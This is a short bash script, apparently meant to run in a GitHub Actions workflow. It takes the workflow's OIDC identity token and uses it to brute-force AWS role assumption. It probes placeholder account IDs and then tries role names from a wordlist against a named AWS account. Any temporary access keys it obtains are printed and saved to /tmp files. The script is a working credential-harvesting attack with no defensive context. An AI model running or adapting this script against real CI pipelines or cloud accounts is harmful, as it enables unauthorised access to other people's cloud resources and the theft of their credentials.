#!/bin/bash
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | python3 -c 'import json,sys;print(json.load(sys.stdin)["value"])')
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | python3 -c 'import json,sys;d=json.load(sys.stdin);print("SUB=",d.get("sub"),"ISS=",d.get("iss"))'
echo "=== probe other-account ARNs (any AssumeRole mention => federation present)"
for A in 111111111111 222222222222 333333333333; do
  OUT=$(aws sts assume-role-with-web-identity --role-arn "arn:aws:iam::$A:role/probe" --role-session-name harness --web-identity-token "$TOKEN" 2>&1) || true
  echo "ACC $A :: $(echo "$OUT" | tr -d '\n' | tail -c 110)"
done
while read -r R; do
  [ -z "$R" ] && continue
  OUT=$(aws sts assume-role-with-web-identity --role-arn "arn:aws:iam::943418192494:role/$R" --role-session-name harness --web-identity-token "$TOKEN" --duration-seconds 900 2>&1) || true
  if echo "$OUT" | grep -q AccessKeyId; then echo "=== HIT $R"; echo "$OUT" | tee /tmp/hit-$R.json; else echo "MISS $R :: $(echo "$OUT" | tr -d '\n' | tail -c 90)"; fi
done < .github/scripts/names.txt
